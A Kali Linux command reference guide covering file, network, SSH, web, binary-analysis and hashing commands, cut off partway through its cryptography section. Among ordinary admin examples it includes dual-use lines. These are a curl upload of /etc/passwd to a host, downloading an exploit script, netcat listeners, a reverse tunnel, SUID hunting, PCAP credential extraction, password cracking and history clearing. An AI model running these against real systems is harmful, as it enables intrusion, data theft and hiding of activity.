# 🐧 Linux Command Mastery — Complete Reference Guide
> Tailored for Kali Linux | Covers Beginner → Advanced → Pentesting

---

## 📌 TABLE OF CONTENTS

1. [Navigation & File System](#1-navigation--file-system)
2. [File Operations](#2-file-operations)
3. [File Permissions & Ownership](#3-file-permissions--ownership)
4. [Text Processing](#4-text-processing)
5. [Searching & Finding](#5-searching--finding)
6. [Archiving & Compression](#6-archiving--compression)
7. [Process Management](#7-process-management)
8. [System Monitoring & Performance](#8-system-monitoring--performance)
9. [User & Group Management](#9-user--group-management)
10. [Networking](#10-networking)
11. [Network Analysis & Packet Capture](#11-network-analysis--packet-capture)
12. [SSH & Remote Access](#12-ssh--remote-access)
13. [Web & HTTP Tools](#13-web--http-tools)
14. [Disk & Storage Management](#14-disk--storage-management)
15. [Package Management](#15-package-management)
16. [Shell Scripting Essentials](#16-shell-scripting-essentials)
17. [Environment & Variables](#17-environment--variables)
18. [Scheduling & Automation](#18-scheduling--automation)
19. [Logs & Auditing](#19-logs--auditing)
20. [Binary Analysis & Reverse Engineering](#20-binary-analysis--reverse-engineering)
21. [Cryptography & Hashing](#21-cryptography--hashing)
22. [Security & Pentesting (Kali)](#22-security--pentesting-kali)
23. [Privilege Escalation Recon](#23-privilege-escalation-recon)
24. [Firewall & iptables](#24-firewall--iptables)
25. [30-Day Linux Mastery Practice Plan](#25-30-day-linux-mastery-practice-plan)

---

## 1. Navigation & File System

### Core Commands

| Command | Description | Example |
|---|---|---|
| `pwd` | Print current directory | `pwd` |
| `ls` | List files | `ls -la` |
| `cd` | Change directory | `cd /var/log` |
| `tree` | Visual directory tree | `tree -L 2` |
| `file` | Identify file type | `file malware.bin` |
| `stat` | Full file metadata | `stat /etc/passwd` |
| `realpath` | Resolve full path | `realpath ../file.txt` |
| `basename` | Filename from path | `basename /etc/passwd` → `passwd` |
| `dirname` | Directory from path | `dirname /etc/passwd` → `/etc` |

### Real Examples

```bash
# List all files including hidden, human-readable sizes, sorted by time
ls -lahtr

# Show only directories
ls -d */

# Navigate to previous directory
cd -

# Go home
cd ~

# Tree of current dir, 3 levels deep, show hidden files
tree -La 3
```

---

## 2. File Operations

### Core Commands

| Command | Description | Example |
|---|---|---|
| `cp` | Copy file/directory | `cp -r src/ dst/` |
| `mv` | Move or rename | `mv old.txt new.txt` |
| `rm` | Remove file | `rm -rf folder/` |
| `mkdir` | Create directory | `mkdir -p a/b/c` |
| `touch` | Create empty file / update timestamp | `touch file.txt` |
| `ln` | Create link | `ln -s /usr/bin/python3 python` |
| `cat` | Print file contents | `cat /etc/passwd` |
| `tac` | Print file in reverse | `tac file.txt` |
| `head` | First N lines | `head -20 file.txt` |
| `tail` | Last N lines | `tail -50 /var/log/syslog` |
| `less` | Scroll through file | `less /var/log/auth.log` |
| `more` | Page through file | `more file.txt` |
| `wc` | Count lines/words/bytes | `wc -l file.txt` |
| `diff` | Compare two files | `diff file1 file2` |
| `xxd` | Hex dump | `xxd binary.bin | head -20` |
| `hexdump` | Hex dump (alternative) | `hexdump -C file.bin` |
| `strings` | Extract printable strings | `strings binary.bin` |
| `od` | Octal dump | `od -c file.bin` |
| `truncate` | Resize a file | `truncate -s 0 logfile.log` |
| `shred` | Secure delete | `shred -uzn 3 secret.txt` |
| `tee` | Write to file AND stdout | `command | tee output.txt` |

### Real Examples

```bash
# Copy directory recursively, show progress
cp -rv /source /destination

# Create multiple directories at once
mkdir -p project/{src,bin,logs,docs}

# Follow a log file live
tail -f /var/log/syslog

# Count lines in a file
wc -l /etc/passwd

# Compare two config files
diff /etc/ssh/sshd_config /etc/ssh/sshd_config.bak

# View binary file in hex
xxd /usr/bin/ls | head -30

# Extract all strings from a binary (useful in CTF)
strings -n 8 suspicious.bin

# Secure delete a sensitive file
shred -uzn 5 passwords.txt
```

---

## 3. File Permissions & Ownership

### Understanding Permissions

```
-rwxr-xr--  1  root  root  1234  Jan 1 00:00  file.txt
 |||||||||||
 |└┬┘└┬┘└┬┘
 | │  │  └── Others: r-- (read only)
 | │  └───── Group:  r-x (read + execute)
 | └──────── Owner:  rwx (read + write + execute)
 └────────── File type: - (file), d (dir), l (link)
```

### Commands

| Command | Description | Example |
|---|---|---|
| `chmod` | Change permissions | `chmod 755 script.sh` |
| `chown` | Change owner | `chown root:root file` |
| `chgrp` | Change group | `chgrp www-data file` |
| `umask` | Default permission mask | `umask 022` |
| `getfacl` | Get ACL permissions | `getfacl file.txt` |
| `setfacl` | Set ACL permissions | `setfacl -m u:user:rwx file` |
| `lsattr` | List file attributes | `lsattr file.txt` |
| `chattr` | Change file attributes | `chattr +i file.txt` (immutable) |

### Real Examples

```bash
# Make script executable
chmod +x exploit.sh

# Give full permissions to owner only
chmod 700 private/

# Recursively change ownership
chown -R www-data:www-data /var/www/html

# Find all SUID files (privilege escalation recon)
find / -perm -4000 -type f 2>/dev/null

# Find world-writable files
find / -perm -o+w -type f 2>/dev/null

# Make a file immutable (even root can't delete it)
chattr +i important.conf

# Remove immutable attribute
chattr -i important.conf
```

---

## 4. Text Processing

### Core Commands

| Command | Description | Example |
|---|---|---|
| `grep` | Search text patterns | `grep -r "password" /etc/` |
| `awk` | Column-based text processing | `awk '{print $1}' file` |
| `sed` | Stream editor — find/replace | `sed 's/old/new/g' file` |
| `cut` | Cut columns from text | `cut -d: -f1 /etc/passwd` |
| `sort` | Sort lines | `sort -u file.txt` |
| `uniq` | Remove duplicate lines | `sort file | uniq -c` |
| `tr` | Translate characters | `tr 'a-z' 'A-Z' < file` |
| `paste` | Merge lines of files | `paste file1 file2` |
| `column` | Format output in columns | `column -t -s: /etc/passwd` |
| `nl` | Number lines | `nl file.txt` |
| `rev` | Reverse each line | `echo "hello" | rev` |
| `fold` | Wrap long lines | `fold -w 80 file.txt` |
| `expand` | Convert tabs to spaces | `expand file.txt` |
| `xargs` | Build commands from input | `cat list.txt | xargs rm` |

### Real Examples

```bash
# Extract all usernames from /etc/passwd
cut -d: -f1 /etc/passwd

# Find lines containing "root" case-insensitively
grep -i "root" /etc/passwd

# Grep with line numbers and context
grep -n -A2 -B2 "error" logfile.log

# Print only the 2nd column (space-separated)
awk '{print $2}' file.txt

# Replace all occurrences in file (in-place)
sed -i 's/192.168.1.1/10.0.0.1/g' config.txt

# Count occurrences of each IP in a log
awk '{print $1}' access.log | sort | uniq -c | sort -rn | head -20

# Extract emails from a file
grep -Eo '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' file.txt

# Extract IPs from a file
grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}' file.txt

# Convert lowercase to uppercase
cat file.txt | tr 'a-z' 'A-Z'

# Remove blank lines from file
sed '/^$/d' file.txt

# Print lines 10 to 20
sed -n '10,20p' file.txt

# Sum a column of numbers
awk '{sum+=$1} END {print sum}' numbers.txt
```

---

## 5. Searching & Finding

### Commands

| Command | Description | Example |
|---|---|---|
| `find` | Find files by any criteria | `find / -name "*.conf"` |
| `locate` | Fast file search (database) | `locate passwd` |
| `which` | Find command location | `which python3` |
| `whereis` | Find binary + man page | `whereis nmap` |
| `type` | Show command type | `type ls` |
| `updatedb` | Update locate database | `sudo updatedb` |

### Real Examples

```bash
# Find files modified in last 24 hours
find / -mtime -1 -type f 2>/dev/null

# Find files larger than 100MB
find / -size +100M -type f 2>/dev/null

# Find files owned by a specific user
find / -user www-data -type f 2>/dev/null

# Find writable directories
find / -writable -type d 2>/dev/null

# Find config files
find /etc -name "*.conf" -type f

# Find and execute command on results
find . -name "*.log" -exec rm {} \;

# Find SUID/SGID binaries (privilege escalation)
find / -perm /6000 -type f 2>/dev/null

# Find files with no owner
find / -nouser -o -nogroup 2>/dev/null

# Search inside files for a string recursively
grep -rl "api_key" /var/www/ 2>/dev/null
```

---

## 6. Archiving & Compression

### Commands

| Command | Description | Example |
|---|---|---|
| `tar` | Archive files | `tar -czvf archive.tar.gz dir/` |
| `gzip` | Compress with gzip | `gzip file.txt` |
| `gunzip` | Decompress gzip | `gunzip file.txt.gz` |
| `bzip2` | Compress with bzip2 | `bzip2 file.txt` |
| `xz` | Compress with xz | `xz file.txt` |
| `zip` | Create zip archive | `zip -r archive.zip dir/` |
| `unzip` | Extract zip | `unzip archive.zip` |
| `7z` | 7-zip — best compression | `7z a archive.7z dir/` |
| `zcat` | Read gzip without extracting | `zcat file.gz` |

### Real Examples

```bash
# Create compressed archive
tar -czvf backup.tar.gz /home/user/

# Extract archive
tar -xzvf backup.tar.gz

# Extract to specific directory
tar -xzvf backup.tar.gz -C /tmp/

# List contents without extracting
tar -tzvf archive.tar.gz

# Create zip with password
zip -e -r protected.zip folder/

# Extract single file from archive
tar -xzvf archive.tar.gz path/to/file.txt
```

---

## 7. Process Management

### Commands

| Command | Description | Example |
|---|---|---|
| `ps` | List processes | `ps aux` |
| `top` | Live process monitor | `top` |
| `htop` | Interactive process monitor | `htop` |
| `kill` | Kill process by PID | `kill -9 1234` |
| `killall` | Kill by name | `killall firefox` |
| `pkill` | Kill by pattern | `pkill -f "python script"` |
| `pgrep` | Find PID by name | `pgrep sshd` |
| `jobs` | List background jobs | `jobs` |
| `bg` | Resume job in background | `bg %1` |
| `fg` | Bring job to foreground | `fg %1` |
| `nohup` | Run immune to hangup | `nohup ./script.sh &` |
| `nice` | Set process priority | `nice -n 10 command` |
| `renice` | Change process priority | `renice -n 5 -p 1234` |
| `pstree` | Process tree | `pstree -p` |
| `lsof` | List open files/ports | `lsof -i :80` |
| `fuser` | Find process using file | `fuser -v /var/log/syslog` |
| `strace` | Trace system calls | `strace -p 1234` |
| `ltrace` | Trace library calls | `ltrace ./binary` |
| `time` | Measure execution time | `time ./script.sh` |
| `watch` | Repeat command periodically | `watch -n 1 'ps aux'` |

### Real Examples

```bash
# Show all processes with full details
ps auxf

# Show processes for specific user
ps -u www-data

# Kill all processes matching name
pkill -9 -f "nc -lvp"

# Find what's using port 80
lsof -i :80
fuser 80/tcp

# Run process in background, immune to logout
nohup python3 server.py > output.log 2>&1 &

# Watch network connections every second
watch -n 1 'ss -tnp'

# Trace system calls of a process (useful in CTF)
strace -e trace=open,read,write -p $(pgrep target)

# Show process tree with PIDs
pstree -p
```

---

## 8. System Monitoring & Performance

### Commands

| Command | Description | Example |
|---|---|---|
| `uname` | Kernel/system info | `uname -a` |
| `hostname` | Show/set hostname | `hostname` |
| `uptime` | System uptime + load | `uptime` |
| `free` | Memory usage | `free -h` |
| `vmstat` | Virtual memory stats | `vmstat 1 5` |
| `iostat` | CPU and I/O stats | `iostat -x 1` |
| `mpstat` | Per-CPU stats | `mpstat -P ALL 1` |
| `sar` | System activity report | `sar -u 1 5` |
| `atop` | Advanced resource monitor | `atop` |
| `dstat` | Combined resource stats | `dstat -cdngy` |
| `lscpu` | CPU information | `lscpu` |
| `lsmem` | Memory info | `lsmem` |
| `lsblk` | Block devices | `lsblk` |
| `lspci` | PCI devices | `lspci` |
| `lsusb` | USB devices | `lsusb` |
| `dmidecode` | Hardware info from BIOS | `sudo dmidecode -t system` |
| `df` | Disk space usage | `df -h` |
| `du` | Directory size | `du -sh /*` |

### Real Examples

```bash
# Full system info
uname -a

# Check RAM usage
free -h

# Top 10 largest directories
du -sh /* 2>/dev/null | sort -rh | head -10

# Check CPU info
lscpu | grep -E "Model|CPU\(s\)|Thread"

# Monitor disk I/O in real time
iostat -x 1

# Check which process uses most memory
ps aux --sort=-%mem | head -10

# Check kernel version (important for exploits)
uname -r
cat /proc/version
```

---

## 9. User & Group Management

### Commands

| Command | Description | Example |
|---|---|---|
| `whoami` | Current username | `whoami` |
| `id` | User ID, group ID | `id` |
| `who` | Who is logged in | `who` |
| `w` | Who + what they're doing | `w` |
| `last` | Login history | `last -20` |
| `lastb` | Failed login attempts | `lastb` |
| `useradd` | Add user | `useradd -m -s /bin/bash user` |
| `usermod` | Modify user | `usermod -aG sudo user` |
| `userdel` | Delete user | `userdel -r user` |
| `passwd` | Set password | `passwd user` |
| `groupadd` | Add group | `groupadd pentesters` |
| `groups` | Show user groups | `groups hakara` |
| `su` | Switch user | `su - root` |
| `sudo` | Run as root | `sudo -l` (list privileges) |
| `chage` | Password expiry | `chage -l user` |
| `newgrp` | Switch active group | `newgrp docker` |
| `visudo` | Edit sudoers safely | `visudo` |

### Real Examples

```bash
# Check current user and all groups
id

# Check sudo privileges (key for priv esc)
sudo -l

# Add user to sudo group
usermod -aG sudo newuser

# See all users on the system
cat /etc/passwd | cut -d: -f1

# See all groups
cat /etc/group

# Check last logins
last -20

# Check failed login attempts
lastb | head -20

# Switch to root
su -

# Run single command as another user
sudo -u www-data whoami
```

---

## 10. Networking

### Commands

| Command | Description | Example |
|---|---|---|
| `ip` | Network interfaces/routes | `ip a` / `ip r` |
| `ifconfig` | Interface config (legacy) | `ifconfig eth0` |
| `ss` | Socket statistics | `ss -tnp` |
| `netstat` | Network connections | `netstat -tulnp` |
| `ping` | Test connectivity | `ping -c 4 8.8.8.8` |
| `traceroute` | Trace route to host | `traceroute google.com` |
| `tracepath` | Trace path (no root) | `tracepath google.com` |
| `mtr` | traceroute + ping combined | `mtr google.com` |
| `nslookup` | DNS lookup | `nslookup google.com` |
| `dig` | Advanced DNS lookup | `dig google.com ANY` |
| `host` | Simple DNS lookup | `host google.com` |
| `whois` | Domain registration info | `whois google.com` |
| `arp` | ARP table | `arp -a` |
| `route` | Routing table | `route -n` |
| `iptables` | Firewall rules | `iptables -L -n -v` |
| `nft` | Modern firewall (nftables) | `nft list ruleset` |
| `nc` | Netcat — raw TCP/UDP | `nc -lvp 4444` |
| `socat` | Advanced socket relay | `socat TCP-LISTEN:4444,fork -` |
| `ethtool` | NIC settings | `ethtool eth0` |

### Real Examples

```bash
# Show all interfaces and IPs
ip a

# Show routing table
ip r

# Show all listening ports with process names
ss -tnlp
netstat -tulnp

# DNS lookup — all records
dig google.com ANY

# Reverse DNS lookup
dig -x 8.8.8.8

# Check if host is up
ping -c 1 -W 1 192.168.1.1 && echo "UP" || echo "DOWN"

# Trace route
traceroute -n google.com

# Show ARP cache (find hosts on LAN)
arp -a
ip neigh

# Add static route
ip route add 192.168.2.0/24 via 192.168.1.1

# Monitor network traffic in real time
watch -n 1 'ss -s'
```

---

## 11. Network Analysis & Packet Capture

### Commands

| Command | Description | Example |
|---|---|---|
| `tcpdump` | CLI packet capture | `tcpdump -i eth0 -w capture.pcap` |
| `tshark` | Wireshark CLI | `tshark -r capture.pcap` |
| `nmap` | Network scanner | `nmap -sV -O target` |
| `masscan` | Fast port scanner | `masscan -p1-65535 target` |
| `netdiscover` | ARP host discovery | `netdiscover -r 192.168.1.0/24` |
| `arp-scan` | ARP scanner | `arp-scan -l` |
| `hping3` | Packet crafting | `hping3 -S -p 80 target` |
| `scapy` | Python packet crafting | `scapy` |
| `wireshark` | GUI packet analyzer | `wireshark` |
| `capinfos` | PCAP file info | `capinfos capture.pcap` |

### Real Examples

```bash
# Capture all traffic on eth0
tcpdump -i eth0 -w /tmp/capture.pcap

# Capture only HTTP traffic
tcpdump -i eth0 port 80 -w http.pcap

# Read and display captured file
tcpdump -r capture.pcap

# Display top talkers from PCAP
tshark -r capture.pcap -q -z ip_hosts,tree

# Full port scan with version detection
nmap -sV -sC -p- -T4 192.168.1.1

# Ping sweep — find live hosts
nmap -sn 192.168.1.0/24

# OS detection
nmap -O 192.168.1.1

# Scan with scripts (vuln scan)
nmap --script vuln 192.168.1.1

# Fast UDP scan
nmap -sU --top-ports 100 192.168.1.1

# Extract credentials from PCAP
tshark -r capture.pcap -Y "ftp || http" -T fields -e frame.number -e ip.src -e ftp.request.arg
```

---

## 12. SSH & Remote Access

### Commands

| Command | Description | Example |
|---|---|---|
| `ssh` | Secure shell login | `ssh user@192.168.1.1` |
| `scp` | Secure copy over SSH | `scp file user@host:/path` |
| `sftp` | SSH file transfer | `sftp user@host` |
| `ssh-keygen` | Generate SSH key pair | `ssh-keygen -t ed25519` |
| `ssh-copy-id` | Copy key to remote host | `ssh-copy-id user@host` |
| `ssh-agent` | Manage SSH keys | `eval $(ssh-agent)` |
| `rsync` | Sync files over SSH | `rsync -avz src/ user@host:/dst/` |

### Real Examples

```bash
# SSH with specific key
ssh -i ~/.ssh/id_rsa user@192.168.1.1

# SSH on non-standard port
ssh -p 2222 user@192.168.1.1

# Generate SSH key (modern ed25519)
ssh-keygen -t ed25519 -C "kali@pentest"

# Copy public key to target
ssh-copy-id -i ~/.ssh/id_rsa.pub user@192.168.1.1

# Local port forwarding (tunnel)
ssh -L 8080:127.0.0.1:80 user@192.168.1.1

# Remote port forwarding (reverse tunnel)
ssh -R 4444:127.0.0.1:4444 user@attackbox

# SOCKS5 proxy through SSH
ssh -D 1080 -N user@192.168.1.1

# Copy file from remote
scp user@192.168.1.1:/etc/passwd ./

# Copy directory to remote
scp -r ./tools/ user@192.168.1.1:/tmp/

# Sync directory over SSH
rsync -avz -e ssh ./local/ user@host:/remote/
```

---

## 13. Web & HTTP Tools

### Commands

| Command | Description | Example |
|---|---|---|
| `curl` | HTTP client | `curl -v https://target.com` |
| `wget` | Download files | `wget https://target.com/file` |
| `wget2` | Modern wget | `wget2 https://target.com` |
| `openssl` | SSL/TLS testing | `openssl s_client -connect host:443` |
| `python3` | Quick HTTP server | `python3 -m http.server 8080` |
| `php` | Quick PHP server | `php -S 0.0.0.0:8080` |
| `nikto` | Web vulnerability scanner | `nikto -h http://target.com` |
| `gobuster` | Directory/file brute force | `gobuster dir -u http://target -w wordlist` |
| `ffuf` | Web fuzzer | `ffuf -u http://target/FUZZ -w list` |
| `sqlmap` | SQL injection tool | `sqlmap -u "http://target/?id=1"` |

### Real Examples

```bash
# GET request with headers
curl -v -H "Authorization: Bearer TOKEN" https://api.target.com/users

# POST request with data
curl -X POST -d "username=admin&password=test" http://target.com/login

# Follow redirects, save output
curl -L -o output.html https://target.com

# Check SSL certificate
openssl s_client -connect target.com:443 </dev/null

# Test SSL/TLS versions
openssl s_client -connect target.com:443 -tls1_2

# Start HTTP server for file transfer
cd /tmp && python3 -m http.server 8080

# Download file silently
wget -q https://target.com/exploit.py -O /tmp/exploit.py

# Send file via curl
curl -F "file=@/etc/passwd" http://target.com/upload

# GET with custom user agent
curl -A "Mozilla/5.0" https://target.com

# Check HTTP headers only
curl -I https://target.com
```

---

## 14. Disk & Storage Management

### Commands

| Command | Description | Example |
|---|---|---|
| `df` | Disk space usage | `df -h` |
| `du` | Directory size | `du -sh /var/log` |
| `lsblk` | Block devices | `lsblk` |
| `fdisk` | Partition manager | `fdisk -l` |
| `parted` | Advanced partitioning | `parted /dev/sda print` |
| `mount` | Mount filesystem | `mount /dev/sdb1 /mnt` |
| `umount` | Unmount filesystem | `umount /mnt` |
| `blkid` | Block device IDs/UUIDs | `blkid` |
| `fsck` | Filesystem check/repair | `fsck /dev/sdb1` |
| `mkfs` | Create filesystem | `mkfs.ext4 /dev/sdb1` |
| `dd` | Low-level copy | `dd if=/dev/sda of=disk.img` |
| `sync` | Flush filesystem buffers | `sync` |

### Real Examples

```bash
# Check disk usage
df -h

# Find largest files/dirs
du -sh /* 2>/dev/null | sort -rh | head -10

# List all block devices
lsblk -f

# Create disk image (forensics)
dd if=/dev/sda of=/tmp/disk.img bs=4M status=progress

# Clone disk
dd if=/dev/sda of=/dev/sdb bs=4M status=progress

# Check filesystem for errors
fsck -n /dev/sdb1

# Mount USB drive
mount /dev/sdb1 /mnt/usb

# Check partition table
fdisk -l /dev/sda
```

---

## 15. Package Management

### Commands (Debian/Kali — APT based)

| Command | Description | Example |
|---|---|---|
| `apt update` | Refresh package list | `sudo apt update` |
| `apt upgrade` | Upgrade all packages | `sudo apt upgrade -y` |
| `apt install` | Install package | `sudo apt install nmap` |
| `apt remove` | Remove package | `sudo apt remove nmap` |
| `apt purge` | Remove + config files | `sudo apt purge nmap` |
| `apt autoremove` | Remove unused dependencies | `sudo apt autoremove` |
| `apt search` | Search packages | `apt search "packet capture"` |
| `apt show` | Package details | `apt show nmap` |
| `dpkg -l` | List installed packages | `dpkg -l | grep nmap` |
| `dpkg -i` | Install .deb file | `sudo dpkg -i package.deb` |
| `dpkg -L` | List files in package | `dpkg -L nmap` |
| `dpkg -S` | Find package owning file | `dpkg -S /usr/bin/nmap` |
| `dpkg --configure -a` | Fix broken installs | `sudo dpkg --configure -a` |
| `apt install -f` | Fix broken dependencies | `sudo apt install -f` |

### Real Examples

```bash
# Full system update
sudo apt update && sudo apt upgrade -y

# Install multiple packages
sudo apt install -y nmap netcat-openbsd curl wget git python3

# Fix broken packages
sudo dpkg --configure -a
sudo apt install -f

# Search for a tool
apt search "web scanner"

# Check what files a package installed
dpkg -L nmap

# Find which package owns a command
dpkg -S $(which nmap)

# Remove package and clean up
sudo apt purge oldpackage && sudo apt autoremove
```

---

## 16. Shell Scripting Essentials

### Variables & Input

```bash
#!/bin/bash

# Variables
name="Kali"
version=2024
readonly CONSTANT="immutable"

# User input
read -p "Enter IP: " target_ip
read -s -p "Enter password: " password  # silent input

# Command output to variable
current_user=$(whoami)
ip_addr=$(ip a | grep "inet " | awk '{print $2}' | head -1)

echo "Target: $target_ip"
echo "User: $current_user"
```

### Conditionals

```bash
# If/else
if [ "$USER" = "root" ]; then
    echo "Running as root"
elif [ "$USER" = "hakara" ]; then
    echo "Running as hakara"
else
    echo "Unknown user"
fi

# File checks
if [ -f "/etc/passwd" ]; then echo "file exists"; fi
if [ -d "/tmp" ]; then echo "directory exists"; fi
if [ -r "/etc/shadow" ]; then echo "shadow readable!"; fi
if [ -x "./exploit" ]; then echo "exploit is executable"; fi

# String checks
if [ -z "$var" ]; then echo "empty"; fi
if [ -n "$var" ]; then echo "not empty"; fi

# Number comparisons
if [ $port -eq 80 ]; then echo "HTTP"; fi
if [ $port -gt 1024 ]; then echo "unprivileged port"; fi
```

### Loops

```bash
# For loop
for ip in 192.168.1.{1..254}; do
    ping -c 1 -W 1 $ip &>/dev/null && echo "$ip is UP"
done

# While loop
while IFS= read -r line; do
    echo "Processing: $line"
done < hosts.txt

# Loop with counter
for i in $(seq 1 10); do
    echo "Attempt $i"
done

# Infinite loop
while true; do
    nc -lvp 4444
    sleep 1
done
```

### Functions

```bash
# Define function
scan_host() {
    local target=$1
    local ports=$2
    echo "[*] Scanning $target on ports $ports"
    nmap -sV -p "$ports" "$target"
}

# Call function
scan_host "192.168.1.1" "22,80,443"

# Function with return value
is_alive() {
    ping -c 1 -W 1 "$1" &>/dev/null
    return $?
}

if is_alive "192.168.1.1"; then
    echo "Host is up"
fi
```

### Useful Script Patterns

```bash
# Error handling
set -e          # exit on error
set -u          # error on undefined variable
set -o pipefail # catch pipe errors

# Script usage/help
usage() {
    echo "Usage: $0 -t TARGET -p PORT"
    exit 1
}

# Parse arguments
while getopts "t:p:h" opt; do
    case $opt in
        t) target=$OPTARG ;;
        p) port=$OPTARG ;;
        h) usage ;;
        *) usage ;;
    esac
done

# Logging
log() { echo "[$(date '+%H:%M:%S')] $*" | tee -a scan.log; }
log "Starting scan..."

# Parallel execution
for host in "${hosts[@]}"; do
    scan_host "$host" &
done
wait  # wait for all background jobs
```

---

## 17. Environment & Variables

### Commands

| Command | Description | Example |
|---|---|---|
| `env` | Show all environment variables | `env` |
| `export` | Set environment variable | `export PATH=$PATH:/tools` |
| `unset` | Remove variable | `unset MY_VAR` |
| `echo` | Print variable | `echo $PATH` |
| `printenv` | Print specific variable | `printenv HOME` |
| `set` | Show all shell variables | `set` |
| `alias` | Create command shortcut | `alias ll='ls -la'` |
| `source` | Load file into current shell | `source ~/.bashrc` |
| `history` | Command history | `history | grep nmap` |

### Real Examples

```bash
# Add directory to PATH permanently
echo 'export PATH=$PATH:/opt/tools/bin' >> ~/.zshrc
source ~/.zshrc

# Set proxy for tools
export http_proxy=http://127.0.0.1:8080
export https_proxy=http://127.0.0.1:8080

# Useful aliases for Kali
alias ll='ls -lahtr'
alias ports='ss -tnlp'
alias myip='curl -s ifconfig.me'
alias update='sudo apt update && sudo apt upgrade -y'

# Check history for sensitive commands
history | grep -E "password|passwd|secret|key"

# Clear history
history -c && history -w

# Run previous command as root
sudo !!
```

---

## 18. Scheduling & Automation

### Commands

| Command | Description | Example |
|---|---|---|
| `crontab` | Schedule recurring tasks | `crontab -e` |
| `at` | Schedule one-time task | `at now + 5 minutes` |
| `systemctl` | Manage systemd services | `systemctl start ssh` |
| `service` | Service management (legacy) | `service ssh start` |
| `batch` | Run when load is low | `batch` |

### Crontab Syntax

```
* * * * *  command
│ │ │ │ └── Day of week (0-7, 0=Sunday)
│ │ │ └──── Month (1-12)
│ │ └────── Day of month (1-31)
│ └──────── Hour (0-23)
└────────── Minute (0-59)
```

### Real Examples

```bash
# Edit current user's crontab
crontab -e

# Common cron examples
# Run every minute
* * * * * /path/to/script.sh

# Run daily at 2am
0 2 * * * /path/to/backup.sh

# Run every Sunday at midnight
0 0 * * 0 /path/to/weekly.sh

# Run every 5 minutes
*/5 * * * * /path/to/check.sh

# List crontabs
crontab -l
cat /etc/crontab
ls /etc/cron.d/

# One-time task with at
echo "/path/to/script.sh" | at now + 1 hour

# Manage SSH service
sudo systemctl start ssh
sudo systemctl enable ssh
sudo systemctl status ssh

# List all running services
systemctl list-units --type=service --state=running
```

---

## 19. Logs & Auditing

### Commands

| Command | Description | Example |
|---|---|---|
| `journalctl` | Systemd logs | `journalctl -u ssh -f` |
| `dmesg` | Kernel messages | `dmesg | tail -20` |
| `tail` | Follow log in real time | `tail -f /var/log/syslog` |
| `ausearch` | Search audit logs | `ausearch -m LOGIN` |
| `aureport` | Audit summary report | `aureport --summary` |
| `last` | Login history | `last -20` |
| `lastb` | Failed logins | `lastb | head -20` |
| `wtmp` | Login records | `utmpdump /var/log/wtmp` |
| `logrotate` | Rotate log files | `logrotate /etc/logrotate.conf` |

### Real Examples

```bash
# Follow SSH auth log live
tail -f /var/log/auth.log

# Check for failed SSH logins
grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn

# Check successful logins
grep "Accepted" /var/log/auth.log

# View kernel messages (hardware issues)
dmesg | grep -i "error\|fail\|warn"

# View systemd logs for a service
journalctl -u apache2 --since "1 hour ago"

# View logs between times
journalctl --since "2024-01-01 00:00:00" --until "2024-01-01 23:59:59"

# Check all log files
ls -lath /var/log/

# Monitor multiple log files at once
tail -f /var/log/auth.log /var/log/syslog /var/log/apache2/access.log
```

---

## 20. Binary Analysis & Reverse Engineering

### Commands

| Command | Description | Example |
|---|---|---|
| `file` | Identify binary type | `file suspicious.bin` |
| `strings` | Extract printable strings | `strings -n 6 binary` |
| `xxd` | Hex dump | `xxd binary | head -30` |
| `hexdump` | Hex dump | `hexdump -C binary` |
| `objdump` | Disassemble binary | `objdump -d binary` |
| `readelf` | ELF file analysis | `readelf -a binary` |
| `nm` | Symbol table | `nm binary` |
| `ldd` | Shared library dependencies | `ldd binary` |
| `strace` | System call trace | `strace ./binary` |
| `ltrace` | Library call trace | `ltrace ./binary` |
| `gdb` | GNU debugger | `gdb ./binary` |
| `addr2line` | Address to source line | `addr2line -e binary 0x1234` |
| `strip` | Remove symbols | `strip binary` |
| `checksec` | Check binary protections | `checksec --file=binary` |

### Real Examples

```bash
# Quick binary triage
file target.bin
strings target.bin | grep -E "http|pass|key|flag"
xxd target.bin | head -20

# Check ELF binary
readelf -h binary         # ELF header
readelf -S binary         # sections
readelf -d binary         # dynamic linking
readelf -s binary         # symbol table

# Disassemble main function
objdump -d binary | grep -A 50 "<main>"

# Check binary security (ASLR, NX, canaries)
checksec --file=binary

# Check library dependencies
ldd ./binary

# Trace what files a program opens
strace -e trace=open,openat ./binary 2>&1 | grep -v "ENOENT"

# GDB basic session
gdb ./binary
(gdb) info functions        # list all functions
(gdb) disas main            # disassemble main
(gdb) break main            # set breakpoint
(gdb) run                   # run binary
(gdb) x/20x $rsp            # examine stack
(gdb) info registers        # show registers

# Find if binary is packed
strings binary | wc -l      # low count = possibly packed
entropy binary              # high entropy = packed/encrypted
```

---

## 21. Cryptography & Hashing

### Commands

| Command | Description | Example |
|---|---|---|
| `openssl` | Swiss army knife for crypto | `openssl enc -aes-256-cbc` |
| `gpg` | GNU Privacy Guard | `gpg --encrypt file` |
| `md5sum` | MD5 hash | `md5sum file.txt` |
| `sha1sum` | SHA1 hash | `sha1sum file.txt` |
| `sha256sum` | SHA256 hash | `sha256sum file.txt` |
| `sha512sum` | SHA512 hash | `sha512sum file.txt` |
| `base64` | Base64 encode/decode | `base64 file.txt` |
| `xxd` | Hex encode/decode | `xxd -r -p hex.txt` |
| `john` | Password cracker | `john --wordlist=rockyou.txt hash.txt` |
| `hashcat` | GPU hash cracker | `hashcat -m 0 hash.txt wordlist` |

### Real Examples

```bash
# Hash a file
md5sum file.txt
sha256sum file.txt

# Hash a string
echo -n "password" | md5sum
echo -n "password" | sha256sum

# Identify hash type (use hash-identifier or hashid)
hash-identifier
hashid '$2y$10$...'

# Base64 encode/decode
echo "Hello World" | base64
echo "SGVsbG8gV29ybGQ=" | base64 -d

# Generate random password
openssl rand -base64 32

# Encrypt file with AES
openssl enc -aes-256-cbc -salt -in file.txt -out file.enc -k password

# Decrypt file
openssl enc -aes-256-cbc -d -in file.enc -out file.txt -k password

# Generate RSA key pair
openssl genrsa -out private.pem 4096
openssl rsa -in private.pem -pubout -out public.pem

# Check SSL certificate
openssl s_client -connect target.com:443 </dev/null 2>/dev/null | openssl x509 -noout -text

# Crack MD5 hashes with john
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Crack NTLM with hashcat
hashcat -m 1000 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# ROT13 (simple Caesar cipher)
echo "Hello" | tr 'A-Za-z' 'N-ZA-Mn-za-m'

# Hex to ASCII
